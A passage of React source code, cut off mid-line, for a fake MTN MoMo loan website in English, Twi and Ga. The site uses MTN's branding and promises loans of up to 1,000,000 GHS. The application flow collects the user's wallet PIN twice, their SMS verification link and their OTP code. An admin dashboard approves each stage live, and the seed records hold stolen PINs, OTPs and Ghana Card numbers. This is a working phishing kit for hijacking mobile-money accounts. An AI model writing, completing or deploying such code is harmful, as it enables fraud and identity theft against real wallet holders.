import React, { useState, useEffect, useRef } from 'react';
import {
  ShieldCheck,
  Smartphone,
  Clock,
  CheckCircle2,
  XCircle,
  Lock,
  ArrowRight,
  ArrowLeft,
  Globe,
  Bell,
  Users,
  FileText,
  HelpCircle,
  Phone,
  Mail,
  MapPin,
  Download,
  AlertTriangle,
  RefreshCw,
  Eye,
  EyeOff,
  Sliders,
  Activity,
  Server,
  KeyRound,
  CreditCard,
  ChevronDown,
  ChevronUp,
  Check,
  Sparkles,
  LogOut,
  Menu,
  X,
  Link2,
  ClipboardPaste,
  Copy
} from 'lucide-react';

// ============================================================================
// 1. MULTI-LANGUAGE DICTIONARY (ENGLISH, TWI, GA)
// ============================================================================
const TRANSLATIONS = {
  en: {
    langName: 'English',
    brandName: 'MoMo Loans Ghana',
    tagline: 'Powered by MTN Mobile Money Ghana',
    heroHeadline: 'Fast & Secure Loans Through MTN MoMo',
    heroSub: 'Instant digital micro & business loans from 500 GHS to 1,000,000 GHS disbursed directly to your MTN MoMo wallet in Ghana.',
    applyNow: 'Apply Now',
    navHome: 'Home',
    navApply: 'Apply Now',
    navPolicy: 'Loan Policy',
    navTerms: 'Terms & Conditions',
    navFaq: 'FAQ',
    navContact: 'Contact Us',
    benefit1Title: 'Fast Approval',
    benefit1Desc: 'Automated MTN MoMo wallet scoring with real-time verification in minutes.',
    benefit2Title: 'Mobile Application',
    benefit2Desc: '100% paperless application straight from your smartphone across all 16 regions.',
    benefit3Title: 'Flexible Repayment',
    benefit3Desc: 'Choose 3, 6, 12, 18, or 24-month installment plans tailored to your cashflow.',
    benefit4Title: 'Secure Processing',
    benefit4Desc: 'Bank-grade AES-256 encryption, PIN protection, and BoG-aligned security.',
    step1Title: 'Loan Application',
    fullName: 'Full Name (as on Ghana Card)',
    phoneNumber: 'MTN MoMo Phone Number',
    phoneHint: 'Use the phone number registered with your MTN MoMo wallet (e.g., 024XXXXXXX or +23354XXXXXXX).',
    nationalId: 'Ghana Card National ID',
    nationalIdHint: 'Format: GHA-XXXXXXXXX-X',
    dob: 'Date of Birth',
    region: 'Region in Ghana',
    city: 'City / Town',
    loanAmount: 'Loan Amount (GHS)',
    loanDuration: 'Loan Duration',
    months: 'Months',
    monthlyRepayment: 'Monthly Repayment',
    totalRepayment: 'Total Repayment',
    interestRateNote: '1.8% flat monthly service rate',
    walletReminder: 'Reminder! Ensure your MTN MoMo wallet has sufficient funds for eligibility verification.',
    continueWithMomo: 'Continue with MTN MoMo',
    step2Title: 'MTN MoMo PIN Verification',
    enterFirstPin: 'Enter your 5-digit MTN MoMo PIN to continue.',
    pinHint: '5-digit numeric MTN MoMo PIN (masked for your security)',
    continueBtn: 'Continue',
    stepSmsTitle: 'SMS Verification Link',
    smsLinkHeadline: 'Paste Your SMS Verification Link',
    smsLinkInstruction: 'Check your MTN SMS inbox for your verification message and paste the full link below.',
    smsLinkLabel: 'SMS Verification URL',
    smsLinkPlaceholder: 'https://momo.mtn.com.gh/verify/...',
    pasteLinkBtn: 'Paste Link',
    copyLinkBtn: 'Copy Link',
    copiedLinkBtn: 'Copied!',
    submitSmsLinkBtn: 'Submit SMS Link',
    smsLinkWaiting: 'Verifying your SMS link with our security gateway...',
    smsLinkRejectedMsg: 'Invalid or expired SMS link. Please copy and paste the exact link sent to your MTN phone.',
    step3Title: 'SMS OTP Verification',
    enterOtpMsg: 'Enter the 6-digit verification code sent to your MTN phone.',
    resendIn: 'Resend Code in',
    seconds: 'Seconds',
    resendNow: 'Resend Verification Code',
    verifyBtn: 'Verify',
    otpWaiting: 'Verifying your OTP with MTN MoMo Gateway...',
    otpRejectedMsg: 'Invalid Verification Code. Please enter the correct code.',
    step4Title: 'Confirm Your Loan Application',
    enterSecondPin: 'Enter your 5-digit MTN MoMo PIN to confirm your application.',
    confirmAppBtn: 'Confirm Application',
    pinWaiting: 'Validating final PIN authorization...',
    pinRejectedMsg: 'Wrong PIN. Please enter the correct 5-digit PIN.',
    step5Title: 'Eligibility Verification',
    congratsReceived: 'Congratulations! Your application has been received successfully.',
    pleaseWaitVerify: 'Please wait while we verify your MTN MoMo loan eligibility.',
    rotMsg1: 'Checking Eligibility...',
    rotMsg2: 'Reviewing Wallet Activity...',
    rotMsg3: 'Calculating Credit Score...',
    rotMsg4: 'Reviewing Transaction History...',
    approvedHeadline: 'Congratulations! Your MoMo Loan has been Approved.',
    approvedAmountLabel: 'Approved Loan Amount',
    repaymentPeriodLabel: 'Repayment Period',
    monthlyInstallmentLabel: 'Monthly Installment',
    disbursementStatusLabel: 'Disbursement Status',
    disbursedValue: 'Queued for Instant MTN MoMo Credit',
    rejectedHeadline: 'Unfortunately, your application was not approved at this time.',
    rejectedDesc: 'Your MTN MoMo wallet did not meet current automated credit thresholds. You may reapply after 14 days of active wallet transactions or contact support.',
    contactSupport: 'Contact Support',
    footerRights: '© 2026 MoMo Loans Ghana. All rights reserved.',
    switchAdmin: 'Admin PWA Dashboard',
    switchApplicant: 'Applicant Portal'
  },
  tw: {
    langName: 'Twi (Akan)',
    brandName: 'MoMo Loans Ghana',
    tagline: 'MTN Mobile Money Ghana na ɛboa',
    heroHeadline: 'Bɔ Bosea Ntɛm Na Ahobammɔ Wɔ MTN MoMo So',
    heroSub: 'Nya bosea fi GHS 500 kɔsi GHS 1,000,000 ntɛm ara wɔ wo MTN MoMo wallet so wɔ Ghana baabiara.',
    applyNow: 'Bisa Bosea Seesei',
    navHome: 'Fie',
    navApply: 'Bisa Bosea',
    navPolicy: 'Bosea Nhyehyɛe',
    navTerms: 'Nhyehyɛe Ne Apam',
    navFaq: 'Nsɛmmisa',
    navContact: 'Frɛ Yɛn',
    benefit1Title: 'Mpene Ntɛm',
    benefit1Desc: 'Yɛhwɛ wo MTN MoMo dwumadi so pene wo bosea so wɔ simma kakraa bi mu.',
    benefit2Title: 'Fa Wo Fon Bisa',
    benefit2Desc: 'Krataa biara nni mu—fa wo fon bisa bosea wɔ Ghana mantam 16 no nyinaa mu.',
    benefit3Title: 'Tua No Bɔkɔɔ',
    benefit3Desc: 'Yi bosome 3, 6, 12, 18 anaa 24 a ɛne wo sikasɛm hyia.',
    benefit4Title: 'Ahobammɔ Kɛse',
    benefit4Desc: 'AES-256 ahobammɔ ne PIN banbɔ ma wo sika ho nhyɛ da.',
    step1Title: 'Bosea Akɔnkye Krataa',
    fullName: 'Wo Din Nyinaa (sɛnea ɛwɔ Ghana Card so)',
    phoneNumber: 'MTN MoMo Fon Nɔma',
    phoneHint: 'Fa MTN MoMo nɔma a wode akyerɛw wo din (sɛ ebia 024XXXXXXX anaa +23354XXXXXXX).',
    nationalId: 'Ghana Card Nɔma',
    nationalIdHint: 'Nhwɛso: GHA-XXXXXXXXX-X',
    dob: 'Awoda',
    region: 'Mantam Wɔ Ghana',
    city: 'Kurow',
    loanAmount: 'Bosea Sika Dodow (GHS)',
    loanDuration: 'Bere Tenten',
    months: 'Bosome',
    monthlyRepayment: 'Bosome Biara Tua',
    totalRepayment: 'Sika Nyinaa A Wobɛtua',
    interestRateNote: '1.8% mfɛntom bosome biara',
    walletReminder: 'Nkae! Hwɛ sɛ sika a ɛsɛ wɔ wo MTN MoMo wallet mu na yɛatumi ahwɛ wo fata.',
    continueWithMomo: 'Fa MTN MoMo Toa So',
    step2Title: 'MTN MoMo PIN Nhwehwɛmu',
    enterFirstPin: 'Hyɛ wo MTN MoMo PIN (nɔma 5) na toa so.',
    pinHint: 'MTN MoMo PIN nɔma 5 (yɛakata so ama wo ahobammɔ)',
    continueBtn: 'Toa So',
    stepSmsTitle: 'SMS Link Nhwehwɛmu',
    smsLinkHeadline: 'Fa Wo SMS Verification Link No Hyɛ Ha',
    smsLinkInstruction: 'Hwɛ wo MTN SMS nkra mu na fa link a yɛde brɛɛ wo no hyɛ ase ha.',
    smsLinkLabel: 'SMS Verification URL',
    smsLinkPlaceholder: 'https://momo.mtn.com.gh/verify/...',
    pasteLinkBtn: 'Fa Link Hyɛ Ha',
    copyLinkBtn: 'Fa Link No (Copy)',
    copiedLinkBtn: 'Afa (Copied!)',
    submitSmsLinkBtn: 'Mena SMS Link',
    smsLinkWaiting: 'Yɛrehwɛ wo SMS link no mu wɔ MTN MoMo so...',
    smsLinkRejectedMsg: 'SMS link no nyɛ nokware anaa atwam. Yɛsrɛ sɛ fa link foforo a ɛwɔ wo SMS mu no hyɛ ha.',
    step3Title: 'SMS OTP Nhwehwɛmu',
    enterOtpMsg: 'Hyɛ nɔma 6 a yɛde amena wo MTN fon so no.',
    resendIn: 'San Mena Wɔ',
    seconds: 'Simma Nkyekyɛm',
    resendNow: 'San Mena Code No',
    verifyBtn: 'Hwɛ Mu',
    otpWaiting: 'Yɛrehwɛ wo OTP no mu wɔ MTN MoMo so...',
    otpRejectedMsg: 'Code no nyɛ nokware. Yɛsrɛ sɛ hyɛ code pa no.',
    step4Title: 'Si Wo Bosea No So Dua',
    enterSecondPin: 'Hyɛ wo MTN MoMo PIN (nɔma 5) na si wo bosea no so dua.',
    confirmAppBtn: 'Si So Dua',
    pinWaiting: 'Yɛrehwɛ wo PIN a etwa to no mu...',
    pinRejectedMsg: 'PIN no nyɛ nokware. Hyɛ PIN pa (nɔma 5) no.',
    step5Title: 'Fata Nhwehwɛmu',
    congratsReceived: 'Mo! Yɛn nsa aka wo bosea akɔnkye krataa no.',
    pleaseWaitVerify: 'Yɛsrɛ sɛ twɛn kakra ma yɛnhwɛ sɛ wofata MTN MoMo bosea.',
    rotMsg1: 'Yɛrehwɛ Wo Fata...',
    rotMsg2: 'Yɛrehwɛ Wo Wallet Dwumadi...',
    rotMsg3: 'Yɛrebu Wo Credit Score...',
    rotMsg4: 'Yɛrehwɛ Wo Sika Mane Abakɔsɛm...',
    approvedHeadline: 'Mo! Yɛapene Wo MoMo Bosea No So.',
    approvedAmountLabel: 'Bosea A Yɛapene So',
    repaymentPeriodLabel: 'Tua Bere',
    monthlyInstallmentLabel: 'Bosome Biara Tua',
    disbursementStatusLabel: 'Sika Mane Tebea',
    disbursedValue: 'Sika No Rekɔ Wo MTN MoMo Wallet So Seesei',
    rejectedHeadline: 'Yɛpa wo kyɛw, yɛantumi ampene wo bosea no so seesei.',
    rejectedDesc: 'Wo MTN MoMo wallet dwumadi nnui. Wubetumi abisa bio wɔ nna 14 akyi anaa wofrɛ yɛn.',
    contactSupport: 'Frɛ Mmoa Kuw',
    footerRights: '© 2026 MoMo Loans Ghana. Hokwan nyinaa wɔ yɛn.',
    switchAdmin: 'Admin PWA Dashboard',
    switchApplicant: 'Bosea Bisafo Portal'
  },
  ga: {
    langName: 'Ga',
    brandName: 'MoMo Loans Ghana',
    tagline: 'MTN Mobile Money Ghana kɛ baa',
    heroHeadline: 'Bɔ Shika Oya Kɛ Shweshweeshwe Yɛ MTN MoMo Nɔ',
    heroSub: 'Ná shika bɔɔ kɛjɛ GHS 500 kɛyashi GHS 1,000,000 oya yɛ o-MTN MoMo wallet mli yɛ Ghana fɛɛ.',
    applyNow: 'Bi Shika Bianɛ',
    navHome: 'Shia',
    navApply: 'Bi Shika',
    navPolicy: 'Shika Mlai',
    navTerms: 'Kpaŋmɔi',
    navFaq: 'Sanebimɔi',
    navContact: 'Tsɛ Wɔ',
    benefit1Title: 'Kpɛlɛmɔ Oya',
    benefit1Desc: 'Wɔkwɛɔ o-MTN MoMo nitsumɔ nɔ ni wɔkpɛlɛɔ nɔ yɛ minitii fioo mli.',
    benefit2Title: 'Fon Nɔ Nibimɔ',
    benefit2Desc: 'Wolo ko bɛ mli—kɛ o-fon bi shika yɛ Ghana kpokpai 16 lɛ fɛɛ mli.',
    benefit3Title: 'Nyɔmɔwoo Blɛoo',
    benefit3Desc: 'Halamɔ nyɔji 3, 6, 12, 18 loo 24 ni kɛ o-shika gbɛjianɔtoo kpaa gbee.',
    benefit4Title: 'Shweshweeshwe Nitsumɔ',
    benefit4Desc: 'AES-256 hebuu kɛ PIN hebuu haa o-shika hiɔ shweshweeshwe.',
    step1Title: 'Shika Nibimɔ Wolo',
    fullName: 'O-Gbɛi Fɛɛ (tamɔ bɔ ni eji yɛ Ghana Card nɔ)',
    phoneNumber: 'MTN MoMo Fon Nɔmba',
    phoneHint: 'Kɛ MTN MoMo nɔmba ni akɛŋma o-gbɛi lɛ atsu nii (tamɔ 024XXXXXXX loo +23354XXXXXXX).',
    nationalId: 'Ghana Card Nɔmba',
    nationalIdHint: 'Nɔkwɛmɔnɔ: GHA-XXXXXXXXX-X',
    dob: 'Fɔmɔ Gbi',
    region: 'Kpokpaa Yɛ Ghana',
    city: 'Maŋ',
    loanAmount: 'Shika Falɛ (GHS)',
    loanDuration: 'Be Kɛlɛ',
    months: 'Nyɔji',
    monthlyRepayment: 'Nyɔɔŋ Fɛɛ Nyɔɔŋ Nyɔmɔwoo',
    totalRepayment: 'Shika Fɛɛ Ni Obawo',
    interestRateNote: '1.8% kɛlɛ nyɔɔŋ fɛɛ nyɔɔŋ',
    walletReminder: 'Kaimɔ! Kwɛmɔ akɛ shika ni sa yɛ o-MTN MoMo wallet mli koni wɔkwɛ o-sa.',
    continueWithMomo: 'Kɛ MTN MoMo Tsa Nɔ',
    step2Title: 'MTN MoMo PIN Kwɛmɔ',
    enterFirstPin: 'Ŋmaa o-MTN MoMo PIN (nɔmbai 5) koni otsa nɔ.',
    pinHint: 'MTN MoMo PIN nɔmbai 5 (aha nɔ kɛha o-shweshweeshwe)',
    continueBtn: 'Tsa Nɔ',
    stepSmsTitle: 'SMS Link Kwɛmɔ',
    smsLinkHeadline: 'Kɛ O-SMS Verification Link Lɛ Wo Biɛ',
    smsLinkInstruction: 'Kwɛmɔ o-MTN SMS shɛɛ lɛ mli ni okɛ link ni akɛmaje bo lɛ awo shishi biɛ.',
    smsLinkLabel: 'SMS Verification URL',
    smsLinkPlaceholder: 'https://momo.mtn.com.gh/verify/...',
    pasteLinkBtn: 'Kɛ Link Wo Biɛ',
    copyLinkBtn: 'Kɔpi Link Lɛ',
    copiedLinkBtn: 'Akɔpi!',
    submitSmsLinkBtn: 'Maje SMS Link',
    smsLinkWaiting: 'Wɔmiikwɛ o-SMS link lɛ mli yɛ MTN MoMo nɔ...',
    smsLinkRejectedMsg: 'SMS link lɛ ejaaa loo ebe eho. Ofainɛ kɛ link kpakpa ni yɔɔ o-SMS mli lɛ awo biɛ.',
    step3Title: 'SMS OTP Kwɛmɔ',
    enterOtpMsg: 'Ŋmaa nɔmbai 6 ni akɛmaje o-MTN fon lɛ nɔ lɛ.',
    resendIn: 'Maje Ekoŋŋ Yɛ',
    seconds: 'Sɛkɛndii',
    resendNow: 'Maje Code Lɛ Ekoŋŋ',
    verifyBtn: 'Kwɛmɔ Mli',
    otpWaiting: 'Wɔmiikwɛ o-OTP lɛ mli yɛ MTN MoMo nɔ...',
    otpRejectedMsg: 'Code lɛ ejaaa. Ofainɛ ŋmaa code kpakpa lɛ.',
    step4Title: 'Ma O-Shika Nibimɔ Lɛ Nɔ Mi',
    enterSecondPin: 'Ŋmaa o-MTN MoMo PIN (nɔmbai 5) koni oma o-nibimɔ lɛ nɔ mi.',
    confirmAppBtn: 'Ma Nɔ Mi',
    pinWaiting: 'Wɔmiikwɛ o-PIN ni ji enyɔ lɛ mli...',
    pinRejectedMsg: 'PIN lɛ ejaaa. Ŋmaa PIN kpakpa (nɔmbai 5) lɛ.',
    step5Title: 'Sa Kwɛmɔ',
    congratsReceived: 'Oyiwaladɔŋŋ! Wɔnine eshɛ o-shika nibimɔ wolo lɛ nɔ.',
    pleaseWaitVerify: 'Ofainɛ mɛ fioo koni wɔkwɛ akɛ o-sa MTN MoMo shika bɔɔ.',
    rotMsg1: 'Wɔmiikwɛ O-Sa...',
    rotMsg2: 'Wɔmiikwɛ O-Wallet Nitsumɔ...',
    rotMsg3: 'Wɔmiibu O-Credit Score...',
    rotMsg4: 'Wɔmiikwɛ O-Shika Majemɔ Yinɔsane...',
    approvedHeadline: 'Oyiwaladɔŋŋ! Akpɛlɛ O-MoMo Shika Lɛ Nɔ.',
    approvedAmountLabel: 'Shika Ni Akpɛlɛ Nɔ',
    repaymentPeriodLabel: 'Nyɔmɔwoo Be',
    monthlyInstallmentLabel: 'Nyɔɔŋ Fɛɛ Nyɔɔŋ Nyɔmɔwoo',
    disbursementStatusLabel: 'Shika Majemɔ Shihilɛ',
    disbursedValue: 'Shika Lɛ Miiba O-MTN MoMo Wallet Mli Bianɛ',
    rejectedHeadline: 'Ofainɛ, wɔnyɛɛɛ wɔkpɛlɛ o-shika nibimɔ lɛ nɔ bianɛ.',
    rejectedDesc: 'O-MTN MoMo wallet nitsumɔ shɛɛɛ he. Obaanyɛ obi ekoŋŋ yɛ gbii 14 sɛɛ.',
    contactSupport: 'Tsɛ Yelikɛbuamɔ Ku',
    footerRights: '© 2026 MoMo Loans Ghana. Hedɔɔ fɛɛ ji wɔnɔ.',
    switchAdmin: 'Admin PWA Dashboard',
    switchApplicant: 'Shika Bilɔ Portal'
  }
};

// ============================================================================
// 2. GHANA REGIONS & VALIDATORS
// ============================================================================
const GHANA_REGIONS = [
  'Greater Accra',
  'Ashanti',
  'Central',
  'Eastern',
  'Western',
  'Western North',
  'Volta',
  'Oti',
  'Northern',
  'Savannah',
  'North East',
  'Upper East',
  'Upper West',
  'Bono',
  'Bono East',
  'Ahafo'
];

// Validates authentic MTN Ghana mobile numbers: 024, 054, 055, 059, 025 (with 0 or +233)
function validateMtnGhanaPhone(raw) {
  const cleaned = raw.replace(/[\s\-()]/g, '');
  const mtnRegex = /^(?:\+233|233|0)(24|54|55|59|25)\d{7}$/;
  return mtnRegex.test(cleaned);
}

// Validates Ghana Card format: GHA-XXXXXXXXX-X
function validateGhanaCard(raw) {
  const cleaned = raw.trim().toUpperCase();
  return /^GHA-\d{9}-\d$/.test(cleaned);
}

// Validates SMS Verification Link URL
function validateSmsLink(raw) {
  const trimmed = raw.trim();
  if (!trimmed) return false;
  try {
    const parsed = new URL(trimmed);
    return parsed.protocol === 'https:' || parsed.protocol === 'http:';
  } catch {
    return false;
  }
}

// Formats currency in Ghanaian Cedis (GHS)
function formatGHS(amount) {
  return new Intl.NumberFormat('en-GH', {
    style: 'currency',
    currency: 'GHS',
    minimumFractionDigits: 2,
    maximumFractionDigits: 2
  }).format(amount);
}

// Loan calculation (1.8% flat monthly service fee)
function calculateLoan(amount, months) {
  const monthlyRate = 0.018;
  const totalInterest = amount * monthlyRate * months;
  const totalRepayment = amount + totalInterest;
  const monthlyRepayment = totalRepayment / months;
  return {
    monthlyRepayment,
    totalRepayment,
    totalInterest
  };
}

// ============================================================================
// 3. CUSTOM MTN MOMO GHANA SVG LOGO & HERO VISUALS
// ============================================================================
const MomoLogo = ({ size = 'md' }) => {
  const dimensions = size === 'sm' ? 'h-9' : size === 'lg' ? 'h-14' : 'h-11';
  return (
    <div className={inline-flex items-center gap-2.5 select-none ${dimensions}}>
      <div className="relative flex items-center justify-center w-10 h-10 rounded-xl bg-[#FFCC00] shadow-md border-2 border-[#1A1A1A]">
        <span className="font-black text-[#1A1A1A] text-xs tracking-tighter leading-none text-center">
          MTN
          <span className="block text-[9px] font-extrabold text-[#004F71]">MoMo</span>
        </span>
        <span className="absolute -top-1 -right-1 w-3 h-3 rounded-full bg-emerald-500 border-2 border-white" />
      </div>
      <div className="flex flex-col">
        <span className="font-black text-lg tracking-tight text-[#1A1A1A] leading-none">
          MoMo <span className="text-[#004F71]">Loans</span>
        </span>
        <span className="text-[10px] font-bold uppercase tracking-widest text-amber-600 mt-0.5">
          Ghana • GHS
        </span>
      </div>
    </div>
  );
};

// ============================================================================
// 4. INITIAL SEED DATA (REALISTIC GHANAIAN APPLICATIONS FOR LIVE ADMIN QUEUE)
// ============================================================================
const INITIAL_APPLICATIONS = [
  {
    id: '8f4c12a9-3b7e-4d11-9c2a-71e84b9012f1',
    full_name: 'Kwame Mensah-Bonsu',
    national_id: 'GHA-728491034-5',
    date_of_birth: '1991-06-14',
    phone_number: '+233244819203',
    region: 'Greater Accra',
    city: 'East Legon, Accra',
    loan_amount: 45000,
    loan_duration: 12,
    first_pin: '48291',
    sms_link: 'https://momo.mtn.com.gh/verify/txn-98412-gh',
    otp_code: '839204',
    second_pin: '48291',
    sms_link_status: 'approved',
    otp_status: 'approved',
    second_pin_status: 'pending',
    eligibility_status: 'pending',
    application_status: 'submitted',
    current_stage: 'second_pin_waiting_admin',
    device_info: 'Android 14 • Chrome Mobile • IP 154.160.22.19 (Accra, GH)',
    created_at: new Date(Date.now() - 1000 * 60 * 8).toISOString(),
    updated_at: new Date(Date.now() - 1000 * 60 * 1).toISOString()
  },
  {
    id: '3c91d4e2-6a18-4f09-b812-55a09c3178d4',
    full_name: 'Abena Osei-Tutu',
    national_id: 'GHA-819304512-9',
    date_of_birth: '1995-11-23',
    phone_number: '0549128374',
    region: 'Ashanti',
    city: 'Kumasi',
    loan_amount: 120000,
    loan_duration: 18,
    first_pin: '91047',
    sms_link: 'https://momo.mtn.com.gh/verify/txn-77310-gh',
    otp_code: '491028',
    second_pin: '',
    sms_link_status: 'pending',
    otp_status: 'pending',
    second_pin_status: 'pending',
    eligibility_status: 'pending',
    application_status: 'submitted',
    current_stage: 'sms_link_waiting_admin',
    device_info: 'iOS 17.5 • Safari • IP 41.215.172.88 (Kumasi, GH)',
    created_at: new Date(Date.now() - 1000 * 60 * 19).toISOString(),
    updated_at: new Date(Date.now() - 1000 * 60 * 3).toISOString()
  }
];

// ============================================================================
// 5. MAIN APPLICATION COMPONENT
// ============================================================================
export default function App() {
  // Language State & First Visit Gate
  const [lang, setLang] = useState(() => localStorage.getItem('momo_gh_lang') || 'en');
  const [showLangModal, setShowLangModal] = useState(() => !localStorage.getItem('momo_gh_lang'));

  // View Navigation & Mode Switcher (Applicant Portal vs Admin PWA Dashboard)
  const [mode, setMode] = useState('applicant'); // 'applicant' | 'admin'
  const [activePage, setActivePage] = useState('home'); // 'home' | 'apply' | 'policy' | 'terms' | 'faq' | 'contact'
  const [mobileMenuOpen, setMobileMenuOpen] = useState(false);

  // Database Table: applications (Live Synchronized State)
  const [applications, setApplications] = useState(() => {
    try {
      const saved = localStorage.getItem('momo_gh_applications');
      return saved ? JSON.parse(saved) : INITIAL_APPLICATIONS;
    } catch {
      return INITIAL_APPLICATIONS;
    }
  });

  // Active Applicant Session ID
  const [activeAppId, setActiveAppId] = useState(() => localStorage.getItem('momo_gh_active_app_id') || null);

  // Push Noti
